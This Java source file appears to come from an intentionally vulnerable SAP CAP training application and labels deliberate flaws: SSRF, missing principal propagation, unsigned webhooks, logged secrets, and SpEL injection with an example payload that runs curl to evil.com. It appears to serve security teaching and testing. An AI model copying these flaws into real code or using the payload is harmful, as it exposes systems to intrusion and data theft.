package com.capivara.handlers;

/*
 * =============================================================================
 * CAPivara - Vulnerable CAP Java Application
 * File: srv/src/main/java/com/capivara/handlers/IntegrationHandler.java
 * =============================================================================
 *
 * VULNERABILITIES IN THIS FILE:
 *
 * [VULN-084] SSRF VIA SAP DESTINATION SERVICE — UNVALIDATED DESTINATION NAME
 *   The callExternalSystem action uses a caller-supplied destination name to
 *   look up and call an SAP BTP Destination. Because destination names are not
 *   validated, an attacker can supply the name of an internal system destination
 *   (e.g., "S4HANA-PROD") to proxy requests through the Destination Service
 *   to arbitrary backend systems, including on-premise systems behind the Cloud
 *   Connector that would otherwise be inaccessible.
 *
 * [VULN-085] MISSING PRINCIPAL PROPAGATION IN SERVICE-TO-SERVICE CALLS (CAP-Specific)
 *   The callRemoteService method calls a remote CAP service using a technical
 *   user (service binding credentials) instead of propagating the end-user's
 *   principal via JWT exchange. The remote service sees all requests as coming
 *   from the technical service account, bypassing remote authorization checks.
 *   This is a CAP-specific vulnerability pattern when using RemoteService.
 *
 * [VULN-086] UNVALIDATED WEBHOOK PAYLOAD — MISSING HMAC SIGNATURE VERIFICATION
 *   The receiveWebhook action accepts incoming event payloads without verifying
 *   the HMAC-SHA256 signature that reputable webhook providers include in the
 *   X-Webhook-Signature header. Any caller can forge events and trigger internal
 *   business logic (e.g., fake "order_paid" events).
 *
 * [VULN-087] SPRING EXPRESSION LANGUAGE (SpEL) INJECTION — REMOTE CODE EXECUTION
 *   The evaluateBusinessRule action passes a user-supplied rule expression to
 *   Spring's ExpressionParser without sandboxing. SpEL expressions have access
 *   to the full Java class ecosystem. An attacker can execute arbitrary code:
 *   T(java.lang.Runtime).getRuntime().exec("id")
 *
 * [VULN-088] INSECURE SERVICE BINDING — CREDENTIALS LOGGED AT DEBUG LEVEL
 *   The service binding credentials (client_id, client_secret) obtained from
 *   the VCAP_SERVICES environment variable are passed to the logger at DEBUG
 *   level. Combined with VULN-033 (TRACE-level logging), secrets appear in logs.
 *
 * =============================================================================
 */

import cds.gen.adminservice.*;
import com.sap.cds.services.handler.EventHandler;
import com.sap.cds.services.handler.annotations.On;
import com.sap.cds.services.handler.annotations.ServiceName;
import com.sap.cds.services.persistence.PersistenceService;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.expression.Expression;
import org.springframework.expression.ExpressionParser;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.stereotype.Component;
import org.springframework.web.client.RestTemplate;

import java.net.URI;
import java.util.*;

@Component
@ServiceName(AdminService_.CDS_NAME)
public class IntegrationHandler implements EventHandler {

    private static final Logger log = LoggerFactory.getLogger(IntegrationHandler.class);

    @Autowired
    private PersistenceService db;

    // =========================================================================
    // VULN-084: SSRF VIA UNVALIDATED SAP DESTINATION NAME
    // The caller-supplied destinationName is used to fetch a target URL from the
    // SAP BTP Destination Service. Internal destinations (pointing to S/4HANA,
    // on-premise systems, or private network hosts) become accessible proxies.
    // =========================================================================
    @On(event = "callExternalSystem")
    public void callExternalSystem(CallExternalSystemContext context) {
        String destinationName = context.getDestinationName(); // User-controlled
        String payload         = context.getPayload();

        // VULN-084: No allowlist of permitted destination names.
        // An attacker can supply "InternalFinanceSystem" or "HRDatabase" to reach
        // internal systems that are only accessible through the Cloud Connector.
        String destinationUrl = resolveDestination(destinationName); // Returns internal URL

        // VULN-088: Destination URL (which may include credentials in query params) logged.
        log.debug("Calling destination: name={}, url={}", destinationName, destinationUrl);

        RestTemplate rest = new RestTemplate();
        try {
            // VULN-084: Request proxied to internal system via unvalidated destination.
            String response = rest.postForObject(URI.create(destinationUrl), payload, String.class);
            context.setResult(response);
        } catch (Exception e) {
            context.setResult("Integration error: " + e.getMessage()); // VULN-078
        }
    }

    // =========================================================================
    // VULN-085: MISSING PRINCIPAL PROPAGATION (CAP Remote Service Pattern)
    // RemoteService is invoked with the application's own OAuth2 client credentials
    // rather than exchanging the end-user's JWT via On-Behalf-Of flow.
    // The remote CAP service sees all requests from this service account.
    // =========================================================================
    @On(event = "syncRemoteData")
    public void syncRemoteData(SyncRemoteDataContext context) {
        String remoteEntity = context.getEntityName();

        // VULN-085: Simulating a RemoteService call using a technical user token.
        // In real CAP Java, this would be: remoteService.run(Select.from(remoteEntity))
        // configured with 'credentials' from the service binding, NOT user propagation.
        //
        // The correct pattern uses xsuaa.requestTokenFor(userInfo.getToken()) to
        // propagate the end-user principal. Without it, the remote service grants
        // access based on the technical user's roles (often broader than intended).

        String technicalToken = getServiceBindingToken(); // Service account token — not user's

        // VULN-088: Technical token logged at DEBUG level.
        log.debug("Using technical token for remote call: {}", technicalToken);

        RestTemplate rest = new RestTemplate();
        // Remote service called as technical user — principal propagation missing.
        rest.getForObject("https://remote-cap-service.example.com/odata/v4/" + remoteEntity,
            String.class); // Remote authorization based on technical account, not end-user
    }

    // =========================================================================
    // VULN-086: UNVALIDATED WEBHOOK — NO HMAC SIGNATURE CHECK
    // Any HTTP client can POST to this endpoint and trigger business logic.
    // =========================================================================
    @On(event = "receiveWebhook")
    public void receiveWebhook(ReceiveWebhookContext context) {
        String eventType = context.getEventType();   // e.g., "order_paid"
        String eventData = context.getEventData();   // JSON payload

        // VULN-086: The X-Webhook-Signature header is never retrieved or verified.
        // Fix: compute HMAC-SHA256(webhookSecret, rawBody) and compare with the header
        //      using a constant-time comparison before processing the event.

        // Fake "order_paid" event triggers payment processing without verification.
        if ("order_paid".equals(eventType)) {
            processPaymentEvent(eventData);  // Business logic triggered by unverified event
        } else if ("order_cancelled".equals(eventType)) {
            processCancellation(eventData);
        }

        context.setResult("Webhook processed: " + eventType);
    }

    // =========================================================================
    // VULN-087: SPRING EXPRESSION LANGUAGE (SpEL) INJECTION — RCE
    // User-supplied rule expression evaluated without sandboxing.
    // Example exploit: T(java.lang.Runtime).getRuntime().exec("curl http://evil.com/$(id)")
    // =========================================================================
    @On(event = "evaluateBusinessRule")
    public void evaluateBusinessRule(EvaluateBusinessRuleContext context) {
        String ruleExpression = context.getExpression(); // User-controlled SpEL expression

        // VULN-087: Standard SpelExpressionParser has access to T() (type operator),
        // which can instantiate any Java class including Runtime, ProcessBuilder, etc.
        // Fix: use SimpleEvaluationContext.forReadOnlyDataBinding() which blocks T()
        //      and restricts evaluation to simple property access.
        ExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(ruleExpression); // Full SpEL capabilities

        Object result = expression.getValue(); // VULN-087: Arbitrary code executed here
        context.setResult(result != null ? result.toString() : "null");
    }

    // =========================================================================
    // Helper: resolves destination name to URL — simulates Destination Service
    // In production this would call the SAP Destination Service REST API.
    // =========================================================================
    private String resolveDestination(String destinationName) {
        // Simulated lookup — in real code this calls the Destination Service API
        // and returns whatever URL the destination points to (internal or external).
        return "https://" + destinationName + ".internal.example.com/api/";
    }

    // =========================================================================
    // VULN-088: Service binding token retrieval — token logged at DEBUG level.
    // =========================================================================
    private String getServiceBindingToken() {
        // Simulates reading VCAP_SERVICES and requesting a client_credentials token.
        String clientId     = System.getenv("XSUAA_CLIENT_ID");
        String clientSecret = System.getenv("XSUAA_CLIENT_SECRET");
        // VULN-088: Credentials written to DEBUG log.
        log.debug("Service binding credentials — clientId={}, clientSecret={}", clientId, clientSecret);
        return "technical-service-token-placeholder";
    }

    private void processPaymentEvent(String eventData) {
        log.info("Processing payment event: " + eventData); // VULN-081: log injection
    }

    private void processCancellation(String eventData) {
        log.info("Processing cancellation: " + eventData); // VULN-081: log injection
    }
}
